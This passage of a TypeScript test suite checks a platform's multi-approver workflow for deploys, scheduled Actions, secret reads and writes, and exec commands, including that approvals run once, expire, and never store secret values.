            name: "subscriptions.replace",
            input: {
              source: "acme/shop",
              expected: subs.map(({ id, version }) => ({ id, version })),
              keep: [],
              specs,
            },
          });
          expect(subs.map(({ spec }) => spec.recipe!.name)).toEqual(["welcome"]);
          expect(after.ok).toBe(false);
        });
        for (const [what, spec] of Object.entries({
          "runs offline": {
            on: "place.boot",
            where: { subject: "box" },
            handler: { kind: "command", run: "make" },
            offline: true,
          },
          "starts an operation": {
            on: "place.boot",
            where: { subject: "box" },
            runOn: undefined,
            handler: { kind: "op", op: "action.run", input: { cardId: "app", action: "x" } },
          },
        }))
          scenario("an app whose function " + what, async (f) => {
            prepared(f);
            const one = await send(f, [JSON.parse(JSON.stringify(fn("boot", A, spec)))]);
            expect(one, JSON.stringify(one)).toMatchObject(asks);
            expect(JSON.stringify((await f.view("jo", one.askId!))!.decision)).not.toContain("boot");
            await both(f, one.askId);
            await lands(f, (await send(f, [JSON.parse(JSON.stringify(fn("boot", A, spec)))])).data);
            expect(await all(f)).toEqual([]);
            const after = await compares(f, [JSON.parse(JSON.stringify(fn("boot", A, spec)))]);
            expect(after.error!.message).toMatch(/^"boot": /);
          });
        scenario("Actions: End while the deploy runs", async (f) => {
          prepared(f);
          const first = await deployed(f, [], { backup });
          await lands(f, first.data);
          const next = await deployed(f, [], { backup: { ...backup, run: ["other"] } }, "b");
          const ended = await f.op("jo", "card.look_end", {
            cardId: "app",
            request: first.request,
            action: "backup",
          });
          await lands(f, next.data);
          expect(ended, JSON.stringify(ended)).toMatchObject({ ok: true });
          expect(await approvalOf(f)).toMatchObject({ request: first.request, ended: { why: "end" } });
        });
        const kinds: Record<string, (f: Fixture) => unknown> = {
          "outright, on elsewhere": (f) => {
            f.share(TWO, { who: "kim" });
            f.grant("garden", "bot", { id: "outright" });
          },
          "outright, off": (f) => {
            f.unshare();
            f.flags.enabled = false;
            f.grant("garden", "bot", { id: "outright" });
          },
          "only the app, on elsewhere": (f) => {
            f.share(TWO, { who: "kim" });
            f.grant("app", "bot", { id: "outright", targetKind: "card" });
          },
          "only the app, off": (f) => {
            f.unshare();
            f.flags.enabled = false;
            f.grant("app", "bot", { id: "outright", targetKind: "card" });
          },
          "the app outright, the rest with two": (f) =>
            f.grant("app", "bot", { id: "outright", targetKind: "card" }),
          "one approver, on elsewhere": (f) => {
            f.share(TWO, { who: "kim" });
            f.grant("garden", "bot", { id: "outright", asks: "owner" });
          },
          "one approver, off": (f) => {
            f.unshare();
            f.flags.enabled = false;
            f.grant("garden", "bot", { id: "outright", asks: "owner" });
          },
          "the owner, on elsewhere": () => {},
          "the owner, off": (f) => {
            f.unshare();
            f.flags.enabled = false;
          },
          "a workflow run, outright": (f) => f.grant("garden", "shop", { id: "outright" }),
          "a workflow run, only the app": (f) =>
            f.grant("app", "shop", { id: "outright", targetKind: "card" }),
          "a workflow run, two approvals": (f) => f.share(TWO, { who: "shop" }),
        };
        for (const way of ["compose", "service.apply", "service.publish"])
          for (const [what, share] of Object.entries(kinds))
            scenario(`${way}, as before for the others: ${what}`, async (f) => {
              prepared(f);
              share(f);
              const service = way !== "compose";
              if (service) {
                vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
                const repo = {
                  owner: "acme",
                  name: "shop",
                  slug: "shop",
                  repoId: "777",
                  defaultBranch: "main",
                };
                putCard(
                  f.sql,
                  card("app", {
                    roomId: "garden",
                    placeId: "box",
                    capabilities: { repo, workload: { driver: "service", hostnames: [] } } as never,
                  }),
                );
                f.sites.plugins = [
                  {
                    plugin: "service",
                    version: "3.0.0",
                    external: false,
                    capability: { workload: ["service"] },
                    ops: [
                      { name: "service.publish", mode: "session", level: "control" },
                      { name: "service.apply", mode: "call", level: "control" },
                    ],
                  },
                ];
                f.restart();
              }
              f.changed();
              const who = what.startsWith("the owner") ? "owner" : "bot";
              const runs = what.startsWith("a workflow run");
              const call = (name: string, input: object): Promise<Answer> =>
                runs ? f.run("1", undefined, { name, input }) : f.op(who, name, input);
              const subscriptions = { source: "acme/shop", specs: [fn("welcome")] };
              const base = { cardId: "app", key: f.thumbprint };
              const start = () =>
                way === "compose"
                  ? call("deploy.start", {
                      ...base,
                      hostnames: ["app.example.com"],
                      bundle: {
                        file: "compose.yaml",
                        port: null,
                        environment: "production",
                        recipeKey: "app",
                        dump: null,
                        files: { count: 1, digest: "a".repeat(64) },
                        envNames: ["TOKEN"],
                      },
                      actions: {},
                      subscriptions,
                    })
                  : way === "service.apply"
                    ? call(way, { cardId: "app", command: ["./run"], subscriptions })
                    : call(way, {
                        ...base,
                        command: ["./run"],
                        files: { count: 2, digest: "a".repeat(64) },
                        envNames: [],
                        subscriptions,
                      });
              const log: string[] = [];
              const short = (a: Answer) =>
                a.ok
                  ? "ok" +
                    (a.data?.changed === undefined
                      ? ""
                      : " changed " + a.data.changed + (a.data.askId ? " +asks one" : ""))
                  : a.askId
                    ? a.identityRequest
                      ? "asks several"
                      : "asks one"
                    : "no: " + a.error!.message;
              const stored = () =>
                f
                  .events()
                  .allSubscriptions()
                  .map(({ request }) => (request ? "on approvals" : "own"))
                  .join() || "none";
              let done = await start();
              log.push(short(done));
              if (done.askId) {
                if (done.identityRequest) {
                  log.push(
                    "names it: " +
                      JSON.stringify((await f.view("jo", done.askId))!.decision).includes("welcome"),
                  );
                  await both(f, done.askId);
                } else {
                  log.push("names it: " + JSON.stringify(f.asks()).includes("welcome"));
                  await f.op("owner", "ask.answer", {
                    askId: done.askId,
                    answer: "approve",
                    duration: "once",
                    targetScope: "card",
                    opScope: "op",
                  });
                }
                done = await start();
                log.push("again " + short(done));
              }
              if (done.ok && way !== "service.apply") {
                expect(await f.opens(done.data)).toMatchObject({ ok: true });
                f.report(done.data.jobId, { kind: "start" });
                f.report(done.data.jobId, way === "compose" ? live : { kind: "exit", code: 0, signal: null });
                await new Promise((resolve) => setTimeout(resolve, 20));
              }
              log.push("stands " + stored());
              const expected = f
                .events()
                .allSubscriptions()
                .map(({ id, version }) => ({ id, version }));
              const after = await call("subscriptions.replace", {
                source: "acme/shop",
                expected,
                keep: [],
                specs: subscriptions.specs,
              });
              log.push("compare " + short(after), "stands " + stored());
              const several = log.includes("asks several");
              expect(log.filter((each) => each.startsWith("names it"))).toEqual(
                log.some((each) => each.startsWith("asks")) ? [`names it: ${several}`] : [],
              );
              expect(log).toContain(several ? "stands on approvals" : "stands none");
              if (several) expect(log).toContain("compare ok changed 0");
            });
      });
    });

    scenario("one request covers the app and what it runs at night", async (f) => {
      const start = ready(f);
      const { askId } = await send(f, { backup });
      const { lines } = (await f.view("jo", askId!))!.decision!;
      const of = (wanted: string) => lines.flatMap(({ kind, text }) => (kind === wanted ? [text] : []));
      expect(of("decides").join()).toContain(
        "Action backup · Runs by itself, every day at 03:00 UTC, as bot.",
      );
      expect(of("detail")).toContain(
        "What runs by itself works on your approvals, as bot. Nobody is asked again.",
      );
      expect(of("decides").join()).not.toContain("0 3 * * *");
      expect(of("detail").join()).toContain('Its schedule: "0 3 * * *" (UTC)');
      expect(of("differs").join()).toContain("programs and scripts as they are on the machine");
      expect(of("decides").join()).toContain("Variables: TOKEN");
      expect(of("final")).toEqual([
        '"backup" can do everything on box, and bot could copy its key. That works until an owner connects box again.',
        "Nothing takes back what a run did.",
      ]);
      const request = await deployed(f, { backup });
      expect(request).toBe(askId);
      expect(await approvalOf(f)).toMatchObject({ request, by: ["jo", "owner"], ended: null });
      for (let nights = 1; nights <= 9; nights++) {
        await night(f);
        f.sweeps();
        const { id } = f.sql
          .exec("SELECT id FROM jobs WHERE kind='action' ORDER BY rowid DESC LIMIT 1")
          .one();
        f.report(id as string, { kind: "start" });
        f.report(id as string, { kind: "exit", code: 0, signal: null });
      }
      expect(start).toHaveBeenCalledTimes(9);
    });

    scenario("each Action keeps only what people approved for it", async (f) => {
      ready(f);
      putCard(f.sql, card("vault", { roomId: "garden" }));
      await f.op("owner", "values.set", { cardId: "vault", key: "K", value: "v", preview: false });
      f.changed();
      const sync = { ...backup, title: "Sync", run: ["sync"], secrets: ["vault"] };
      const request = await deployed(f, { backup, sync });
      const needs = (name: string) => [...approvedFor(f.sql, request, name).needs].join();
      expect(needs("sync")).toContain('"targetId":"vault"');
      expect(needs("backup")).toContain('"targetId":"box"');
      expect(needs("backup")).not.toContain('"targetId":"vault"');
      expect(needs("another")).toBe("");
      expect(await approvalOf(f)).toMatchObject({ request, ended: null });
    });

    scenario("the next deploy leaves an Action as it is, also one that somebody ended", async (f) => {
      const start = ready(f);
      const clean = { ...backup, title: "Clean", run: ["prune"] };
      const request = await deployed(f, { backup, clean });
      const ended = { cardId: "app", request, action: "backup" };
      expect(await f.op("jo", "card.look_end", ended)).toMatchObject({ ok: true });
      const { askId } = await send(f, { backup, clean }, "b");
      expect((await f.view("jo", askId!))!.decision!.lines.filter(({ kind }) => kind === "differs")).toEqual(
        [],
      );
      await deployed(f, { backup, clean }, "b");
      expect(await approvalOf(f)).toMatchObject({ request, ended: { why: "end" } });
      expect(await approvalOf(f, "clean")).toMatchObject({ request, ended: null });
      // A changed one rests on the deploy that brings it.
      const other = { backup, clean: { ...clean, run: ["prune", "all"] } };
      const next = await deployed(f, other, "c");
      expect(await approvalOf(f, "clean")).toMatchObject({ request: next, ended: null });
      await night(f);
      expect(start).toHaveBeenCalledTimes(1);
    });

    scenario("a deploy that fails changes no Action", async (f) => {
      ready(f);
      await both(f, (await send(f, { backup })).askId);
      const { data } = await send(f, { backup });
      expect(await f.opens(data)).toMatchObject({ ok: true });
      f.report(data.jobId, { kind: "start" });
      f.report(data.jobId, { kind: "exit", code: 1, signal: null });
      expect(await approvalOf(f)).toBeUndefined();
      const again = await send(f, { backup });
      await lands(f, again.data);
      expect(await approvalOf(f)).toMatchObject({ ended: null });
    });

    scenario("leaves what the owner took away while the machine worked on it", async (f) => {
      const start = ready(f);
      const clean = { ...backup, title: "Clean", run: ["prune"] };
      await deployed(f, { backup, clean });
      const next = { backup: { ...backup, run: ["new"] }, clean };
      await both(f, (await send(f, next, "b")).askId);
      const { data } = await send(f, next, "b");
      const left = { backup: { ...backup } };
      expect(await f.op("owner", "actions.configure", { cardId: "app", actions: left })).toMatchObject({
        ok: true,
      });
      await lands(f, data);
      expect(await approvalOf(f, "clean")).toBeUndefined();
      await night(f);
      expect(start).toHaveBeenCalledTimes(1);
    });

    scenario("asks nobody when the share does not reach what an Action needs", async (f) => {
      // The machine stands in another Room.
      const refused = await send(f, { backup });
      expect(refused.error!.message).toContain("exec.run on a machine that you do not see");
      ready(f);
      f.unshare();
      f.share(TWO, { ops: ["deploy.*"] });
      f.changed();
      const ping = { kind: "http", title: "Ping", level: "use", url: "https://up.example.org/" };
      const alone = await send(f, { ping: { ...ping, schedule: "0 3 * * *" } });
      expect(alone.error!.message).toContain("cannot give what it also needs: actions.configure on app");
      expect(f.requests()).toEqual([]);
      expect(await send(f, { ping })).toMatchObject(asks);
    });

    scenario("an owner deploys them as before", async (f) => {
      const start = ready(f);
      f.unshare();
      f.grant("garden", "bot");
      f.changed();
      const { data } = await send(f, { backup });
      await lands(f, data);
      expect(await approvalOf(f)).toBeNull();
      await night(f);
      expect(start).toHaveBeenCalledTimes(1);
    });
  });

  scenario("goes on after new shares, before and after its start", async (f) => {
    const { askId } = await f.deployApp();
    await f.approve("owner", askId);
    f.shareWith("kim", { targetId: "app" });
    await f.approve("jo", askId);
    const { data } = await f.deployApp();
    f.shareWith("everyone", { targetId: "app", level: "view" });
    expect(await f.opens(data)).toMatchObject({ ok: true });
    f.report(data.jobId, { kind: "start" });
    f.report(data.jobId, live);
    expect(outcomes(f)).toEqual(["confirmed"]);
  });

  scenario("compares nothing for somebody who may not see the app", async (f) => {
    const hostnames = ["app.example.com", "internal-billing.example.com"];
    const workload = { driver: "compose", hostname: "app.example.com", hostnames };
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities: { workload } }));
    await both(f, (await f.deployApp("a", {}, { hostnames })).askId);
    const { data } = await f.deployApp("a", {}, { hostnames });
    expect(await f.opens(data)).toMatchObject({ ok: true });
    f.report(data.jobId, { kind: "start" });
    f.report(data.jobId, live);
    await vi.waitUntil(
      () => f.sql.exec("SELECT 1 FROM plugin_kv WHERE plugin_kind='deploy-says'").toArray().length > 0,
    );

    const page = async (who: string) => {
      const { askId } = await f.deployApp("a", {}, { hostAccess: ["docker-socket"] });
      return (await f.view(who, askId!))!.effects.join("\n");
    };
    const box = { id: "box", targetKind: "card", targetId: "box" };
    f.grant("shed", "jo");
    f.shareAll([
      { id: "share", targetId: "garden", requirements: TWO },
      { ...box, requirements: TWO },
    ]);
    expect(await page("jo")).toContain("Address: gone internal-billing.example.com");
    // Now jo decides only on the machine.
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    f.grant("garden", "kim");
    f.shareAll([
      { id: "share", targetId: "garden", requirements: [approval("owner"), approval("kim")] },
      { ...box, requirements: TWO },
    ]);
    const hidden = await page("jo");
    expect(hidden).toContain("may not see the app, so the page does not compare it");
    expect(hidden).toContain("app.example.com");
    expect(hidden).not.toContain("billing");
  });

  scenario("asks nobody when the call does not name its files", async (f) => {
    const refused = await f.deployApp("a", { files: undefined });
    expect(refused.error?.message).toContain("which files and variables it sends");
    expect(f.requests()).toEqual([]);
  });

  for (const [name, change] of [
    ["the share goes", (f: Fixture) => f.unshare()],
    ["an approver leaves", (f: Fixture) => f.dropOwner()],
    ["kitshn pauses", (f: Fixture) => f.pause(true)],
    [
      "another login takes the place of an approver",
      (f: Fixture) => f.sql.exec("UPDATE members SET external_id='new@example.com' WHERE id='jo'"),
    ],
    ["a day", (f: Fixture) => f.sql.exec("UPDATE deploy_starts SET at=1")],
    [
      "another release went live",
      (f: Fixture) =>
        f.sql.exec(
          "UPDATE card_capabilities SET config=json_set(config,'$.deploy',json(?)) WHERE card_id='app' AND capability='workload'",
          JSON.stringify({
            activeRelease: "r-2",
            retainedReleases: [],
            commit: null,
            strategy: "recreate",
            at: 1,
          }),
        ),
    ],
    [
      "somebody changed its addresses",
      (f: Fixture) =>
        f.sql.exec(
          "UPDATE card_capabilities SET config=json_set(config,'$.hostnames',json('[\"b.example.com\"]')) WHERE card_id='app' AND capability='workload'",
        ),
    ],
  ] as const)
    scenario(`gives its machine nothing after ${name}`, async (f) => {
      await both(f, (await f.deployApp()).askId);
      const { data } = await f.deployApp();
      change(f);
      expect(await f.opens(data)).toMatchObject({ ok: false });
      expect((await f.deployApp()).ok).toBe(false);
    });
});

/** Everything that the object keeps, except the values themselves. */
const kept = (f: Fixture) =>
  f.sql
    .exec<{ name: string }>(
      "SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE '\\_%' ESCAPE '\\' AND name <> 'values'",
    )
    .toArray()
    .map(({ name }) => name + JSON.stringify(f.sql.exec(`SELECT * FROM "${name}"`).toArray()))
    .join("\n");

describe("secrets and values under a share that needs two approvals", () => {
  const SECRET = "s3cret-4711";
  const PLAIN = "plain-0815";
  const of = (key: string) => ({ cardId: "api", key });
  const text = async (f: Fixture, asked: Answer) => {
    const seen = await f.view("jo", asked.askId!);
    return [seen!.text, ...seen!.effects].join("\n");
  };
  const send = async (f: Fixture, name: string, input: object, id?: string) =>
    (
      await f.post("bot", "/op/" + name, JSON.stringify(input), id ? { "x-kitshn-request-id": id } : {})
    ).json<Answer>();

  scenario("names the keys once, on approvals, and gives no value", async (f) => {
    for (const [kind, key, value] of [
      ["secrets.set", "TOKEN", SECRET],
      ["values.set", "REGION", PLAIN],
    ] as const)
      expect(await f.op("owner", kind, { ...of(key), value, preview: false })).toMatchObject({ ok: true });
    const list = () => send(f, "secrets.list", { cardId: "api" });
    const look = async () =>
      (
        await f.post("bot", "/op/secrets.list", '{"cardId":"api"}', { "x-kitshn-no-ask": "1" })
      ).json<Answer>();
    expect(await look()).toMatchObject({ ok: false, error: { code: "approval" } });
    expect(f.requests()).toEqual([]);
    const asked = await list();
    expect(asked).toMatchObject(asks);
    expect((await f.view("jo", asked.askId!))!.decision!.undo).toEqual({
      lost: "Whoever asks learns the names of all keys, and no value.",
    });
    await both(f, asked.askId);
    const { data } = await list();
    expect(data.keys.map((each: { key: string }) => each.key).toSorted()).toEqual(["REGION", "TOKEN"]);
    expect(JSON.stringify(data)).not.toMatch(new RegExp(`${SECRET}|${PLAIN}`));
    expect((await list()).askId).not.toBe(asked.askId);
    // Whoever may read one key alone keeps seeing that one, and asks nobody.
    const before = f.requests().length;
    f.grant("garden", "bot", { ops: ["values.read.REGION"] });
    expect(await list()).toMatchObject({ ok: true, data: { keys: [{ key: "REGION", value: PLAIN }] } });
    // Without any share, this card, a foreign one and one that is not there answer the same.
    f.sql.exec("DELETE FROM wires WHERE id='garden-bot'");
    f.unshare();
    const answers = [];
    for (const cardId of ["api", "box", "nothing"]) {
      const { error, askId } = await send(f, "secrets.list", { cardId });
      expect(askId).toBeUndefined();
      answers.push(JSON.stringify(error).replaceAll(cardId, "ID"));
    }
    expect(new Set(answers).size, answers.join(" ")).toBe(1);
    expect(f.requests()).toHaveLength(before);
  });

  for (const id of [undefined, "mine"])
    scenario(
      `writes, reads and deletes once each, and keeps no value${id ? ", by its request ID" : ""}`,
      async (f) => {
        for (const [kind, value] of [
          ["secrets", SECRET],
          ["values", PLAIN],
        ] as const) {
          const write = { ...of("TOKEN"), value, preview: false };
          const calls = [
            [kind + ".set", write, {}],
            [kind + ".read", of("TOKEN"), { value }],
            ["secrets.inject", { cardId: "api", keys: ["TOKEN"] }, { values: { TOKEN: value } }],
            [kind + ".delete", { ...of("TOKEN"), preview: false }, {}],
          ] as const;
          for (const [name, input, data] of calls) {
            const requestId = id && `${id}-${name.replace(".", "-")}`;
            const asked = await send(f, name, input, requestId);
            expect(asked, name).toMatchObject({ ...asks, identityRequest: true });
            expect(await text(f, asked)).not.toContain(value);
            await f.approve("owner", asked.askId);
            expect((await send(f, name, input, requestId)).askId, name).toBe(asked.askId);
            await f.approve("jo", asked.askId);
            expect(await send(f, name, input, requestId), name).toMatchObject({ ok: true, data });
            const read = await f.op("bot", "ask.read", { askId: asked.askId });
            expect(read.data).toMatchObject({ used: true });
            const again = await send(f, name, input, requestId);
            // Whoever got a value may read it again. Anything else asks again, and no kept answer holds the value.
            if (name === "secrets.inject" || name.endsWith(".read"))
              expect(again, name).toMatchObject({ ok: true, data });
            else {
              expect(again, name).not.toMatchObject({ ok: true });
              expect(again.askId).not.toBe(asked.askId);
            }
            expect(kept(f)).not.toContain(value);
          }
        }
      },
    );

  const write = (more: object = {}) => ({ ...of("TOKEN"), value: SECRET, preview: false, ...more });
  const store = (f: Fixture, more: object = {}, kind = "secrets") =>
    f.op("owner", kind + ".set", write(more)).then((done) => expect(done).toMatchObject({ ok: true }));

  scenario("says what is there now, and asks again when that changed", async (f) => {
    const fresh = await f.op("bot", "secrets.set", write());
    expect(await text(f, fresh)).toContain("There is none now.");
    await both(f, fresh.askId);
    await store(f, { value: "from the owner" });
    const next = await f.op("bot", "secrets.set", write());
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(fresh.askId);
    expect(await text(f, next)).toMatch(/Replaces the one from \d+ \w+ \d{4}, [\d:]+ UTC\./);
    // Another value is another call.
    const other = await f.op("bot", "secrets.set", write({ value: "another" }));
    expect(other.askId).not.toBe(next.askId);
    await both(f, next.askId);
    expect(await f.op("bot", "secrets.set", write())).toMatchObject({ ok: true });
    expect((await f.op("owner", "secrets.read", of("TOKEN"))).data).toEqual({ value: SECRET });
    // Only the value for previews: that one is not there yet.
    const preview = await f.op("bot", "secrets.set", write({ preview: true }));
    expect(await text(f, preview)).toMatch(/preview value: true[^]*There is none now\./);
  });

  /** A read on two approvals, which ran once. */
  const readOnce = async (f: Fixture) => {
    await store(f);
    const read = () => f.op("bot", "secrets.inject", { cardId: "api", keys: ["TOKEN"] });
    const got = { ok: true, data: { values: { TOKEN: SECRET } } };
    const asked = await read();
    await both(f, asked.askId);
    expect(await read()).toMatchObject(got);
    return { read, got, askId: asked.askId };
  };

  scenario("reads again for a day on the same approvals, and only exactly that", async (f) => {
    const { read, got, askId } = await readOnce(f);
    f.advance(DAY - HOUR);
    expect(await read()).toMatchObject(got);
    expect(await f.op("bot", "secrets.inject", { cardId: "api", keys: null })).toMatchObject(asks);
    expect(await f.op("bot", "secrets.read", of("TOKEN"))).toMatchObject(asks);
    // A repeat does not make the day longer.
    f.advance(2 * HOUR);
    const next = await read();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(askId);
  });

  const ends: Record<string, (f: Fixture) => unknown> = {
    "somebody replaced the value": (f) => store(f, { value: "newer" }),
    "somebody wrote the same value again": (f) => store(f),
    "the share is another one": (f) => f.share([approval("jo"), approval("kim")]),
    "an approver lost their access": (f) => f.sql.exec("DELETE FROM wires WHERE id='jo'"),
  };
  for (const [why, change] of Object.entries(ends))
    scenario(`does not read again when ${why}`, async (f) => {
      const { read, askId } = await readOnce(f);
      await change(f);
      const next = await read();
      expect(next.ok).toBe(false);
      expect(JSON.stringify(next)).not.toContain(SECRET);
      expect(next.askId).not.toBe(askId);
    });

  scenario(
    "a deploy that reads its keys in each run asks once for the keys and once for the files",
    async (f) => {
      const { read, got } = await readOnce(f);
      const asked = await f.deployWorker();
      await both(f, asked.askId);
      expect(await read()).toMatchObject(got);
      expect(await f.deployWorker()).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
      expect(f.requests()).toEqual(["consumed", "consumed"]);
    },
  );

  scenario("says before anybody approves that it will fail", async (f) => {
    for (const name of ["secrets.read", "secrets.delete"])
      expect(
        await text(
          f,
          await f.op("bot", name, {
            ...of("TOKEN"),
            ...(name === "secrets.delete" ? { preview: false } : {}),
          }),
        ),
      ).toContain("This will fail: there is none now.");
    await store(f, { value: PLAIN }, "values");
    expect(await text(f, await f.op("bot", "secrets.set", write()))).toContain(
      "This will fail: TOKEN is a plain value now.",
    );
  });

  scenario("tells nobody about a name that one approver may not know", async (f) => {
    await store(f);
    // Jo may approve the write, but lists and reads no names.
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    f.grant("garden", "jo", { ops: ["secrets.set"] });
    const send = () => f.op("bot", "secrets.set", write({ value: "another" }));
    const asked = await send();
    const page = await text(f, asked);
    expect(page).toContain("Not everybody who reads this may know whether there is one now.");
    expect(page).not.toContain("Replaces the one");
    // The call still notices that the present one is another one by now.
    await store(f, { value: "in between" });
    expect((await send()).askId).not.toBe(asked.askId);
  });

  scenario("asks both for the keys and the bindings of an app", async (f) => {
    const env = { TOKEN: { kind: "secret", from: "api" } };
    for (const [name, input] of [
      ["stores.env", { cardId: "api", env }],
      ["stores.set_bindings", { cardId: "api", bindings: { stores: ["site"] } }],
    ] as const) {
      const asked = await f.op("bot", name, input);
      expect(asked, name).toMatchObject({ ...asks, identityRequest: true });
      await both(f, asked.askId);
      expect(await f.op("bot", name, input), name).toMatchObject({ ok: true });
      expect((await f.op("bot", name, input)).askId, name).not.toBe(asked.askId);
    }
  });
});

/** The call asks both, runs once after them, and then asks again. */
const once = async (f: Fixture, name: string, input: object, page: RegExp, more: { body?: string } = {}) => {
  const send = () => f.op("bot", name, input, more.body);
  const asked = await send();
  expect(asked, name).toMatchObject({ ...asks, identityRequest: true });
  const seen = await f.view("jo", asked.askId!);
  expect([seen!.text, ...seen!.effects].join("\n"), name).toMatch(page);
  await f.approve("owner", asked.askId);
  expect((await send()).askId, name).toBe(asked.askId);
  await f.approve("jo", asked.askId);
  const done = await send();
  expect(done, name + JSON.stringify(done)).toMatchObject({ ok: true });
  const again = await send();
  // Sent once more it does nothing, or asks anew.
  expect(again.ok && again.data.changeId !== "0", name).toBe(false);
  expect(again.askId, name).not.toBe(asked.askId);
  return done;
};
/** Kim proves with a passkey on the page of a request that it is them. */
async function kimVerifies(f: Fixture, id: string) {
  const row = (await f.view("kim", id))!.rows.find((r) => r.actions.includes("verify"))!;
  const verify = {
    purpose: "access",
    response: { requestId: id, rowId: row.id, nonce: row.nonce, action: "verify" },
  };
  const browser = await f.post("kim", "/api/identity/capabilities", JSON.stringify({ version: 1 }), {
    origin,
  });
  const headers = { origin, cookie: browser.headers.get("set-cookie")!.split(";")[0]! };
  const challenge = await f.post("kim", "/api/identity/challenge", JSON.stringify(verify), headers);
  const { nonce } = await challenge.json<{ nonce: string }>();
  const verified = await f.post("kim", "/op/passkey/identity/respond", JSON.stringify({ ...verify, nonce }), {
    ...headers,
    "cf-access-jwt-assertion": await accessToken("step", { email: "kim@example.com" }),
  });
  expect(await verified.json()).toMatchObject({ accepted: true });
}
type RunMode = (typeof execOps)["exec.run"]["output"]["Type"]["kind"];
const run = ["npm", "run", "x"];
const command = { title: "X", level: "control", run };
/** Each kind of command and Action that somebody can ask for, with its call. A kind without an entry fails. */
const STARTS: Record<string, { op: string; input: object; card?: Record<string, JsonObject> }> = {
  "exec.run": { op: "exec.run", input: { cardId: "box", argv: run } },
  "command Action": {
    op: "action.run",
    input: { cardId: "tool", action: "x" },
    card: { actions: { x: command } },
  },
  "command Action in a service": {
    op: "action.run",
    input: { cardId: "tool", action: "x" },
    card: { workload: { driver: "compose" }, actions: { x: { ...command, service: "web" } } },
  },
  "command Action of a service card": {
    op: "action.run",
    input: { cardId: "tool", action: "x" },
    card: { workload: { driver: "service" }, actions: { x: command } },
  },
  "http Action": {
    op: "action.run",
    input: { cardId: "tool", action: "x" },
    card: {
      actions: { x: { kind: "http", title: "X", level: "control", url: "https://bell.example.org/" } },
    },
  },
};
const MODES: Record<RunMode, object> = { done: { wait: true }, started: { detach: true }, session: {} };

it("has a call for each kind that can be asked", () => {
  const kinds = [
    ...Object.entries(execOps).flatMap(([op, { read }]) =>
      // A stop starts nothing, and a terminal is no command. They have tests of their own.
      read || notAsked(op) || isTerminal(op) || op === "action.run" || op === "jobs.stop" ? [] : [op],
    ),
    ...ACTION_KINDS.map((kind) => `${kind} Action`),
  ];
  expect(kinds.filter((kind) => !(kind in STARTS))).toEqual([]);
});

const starting = Object.entries(STARTS).flatMap(([kind, start]) =>
  Object.entries(MODES).flatMap(([mode, how]) =>
    // The Worker makes the call itself, and always waits for its end.
    kind === "http Action" && mode !== "done"
      ? []
      : (["two approvers", "one approver", "one approver, combined approvals off"] as const).map((who) => ({
          ...start,
          kind,
          mode,
          how,
          who,
        })),
  ),
);
for (const { kind, op, input, card: capabilities, mode, how, who } of starting)
  scenario(`really starts after everybody approved, once: ${kind}, ${mode}, ${who}`, async (f) => {
    if (who === "one approver") f.share([approval("owner")]);
    if (who === "one approver, combined approvals off") {
      f.unshare();
      putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
      f.flags.enabled = false;
      f.grant("garden", "bot", { asks: "owner" });
    }
    const done = { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
    const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
    const outside = vi.mocked(globalThis.fetch);
    const certs = outside.getMockImplementation()!;
    const called = vi.fn(() => new Response("ok"));
    outside.mockImplementation(async (to, init) =>
      String(to instanceof Request ? to.url : to).includes("bell.example.org") ? called() : certs(to, init),
    );
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    if (capabilities) putCard(f.sql, card("tool", { roomId: "garden", placeId: "box", capabilities }));
    const call = () =>
      f.op("bot", op, { ...input, ...how, ...(mode === "session" ? { key: f.thumbprint } : {}) });
    const starts = () => sent.mock.calls.length + called.mock.calls.length;

    const asked = await call();
    expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
    // One approver answers a new request, or an Ask as before.
    const combined = asked.identityRequest === true;
    if (who === "two approvers") await both(f, asked.askId);
    else if (combined) await f.approve("owner", asked.askId);
    else {
      const once = { answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
      const answer = await f.op("owner", "ask.answer", { askId: asked.askId, ...once });
      expect(answer).toMatchObject({ ok: true });
    }
    if (who.endsWith("off")) expect(combined).toBe(false);
    if (mode === "started") {
      // Nobody waits for a detached command, so the last approval starts it.
      await expect.poll(starts).toBe(1);
      expect((await call()).askId).not.toBe(asked.askId);
      expect(starts()).toBe(1);
      return;
    }
    expect(starts()).toBe(0);
    const answer = await call();
    expect(answer).toMatchObject({ ok: true, data: { kind: mode } });
    // The machine opens the Session with the command that everybody approved.
    if (mode === "session") {
      expect(await f.opens(answer.data)).toMatchObject({ ok: true, job: { spec: { argv: run } } });
      expect(await f.opens(answer.data)).toMatchObject({ ok: false });
    } else expect(starts()).toBe(1);
    if (combined)
      expect(await f.view("owner", asked.askId!)).toMatchObject({
        state: "consumed",
        // The machine reports the start of a Session itself.
        ran: { done: "well", started: "runs", session: "starts" }[mode],
      });
    // Its approvals are used, so the next one asks again.
    expect((await call()).askId).not.toBe(asked.askId);
    expect(starts()).toBe(mode === "session" ? 0 : 1);
  });

scenario("a detached command starts by itself once, and checks everything again", async (f) => {
  const done = { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
  const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
  const started = () => sent.mock.calls.length;
  putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
  const call = (more: object = {}) =>
    f.op("bot", "exec.run", { cardId: "box", argv: ["ls"], detach: true, ...more });

  // One approver works as several do.
  f.share([approval("owner")]);
  const first = await call();
  expect(first).toMatchObject({ identityRequest: true, startsItself: true });
  const read = async () => (await f.op("bot", "ask.read", { askId: first.askId })).data;
  expect(await read()).toMatchObject({
    state: "pending",
    next: expect.stringMatching("do not send it again"),
    nextAction: { kind: "wait", onApproval: "startJob" },
  });
  await f.approve("owner", first.askId);
  await expect.poll(started).toBe(1);
  expect(await read()).toMatchObject({ state: "approved", nextAction: { kind: "followJob", cardId: "box" } });

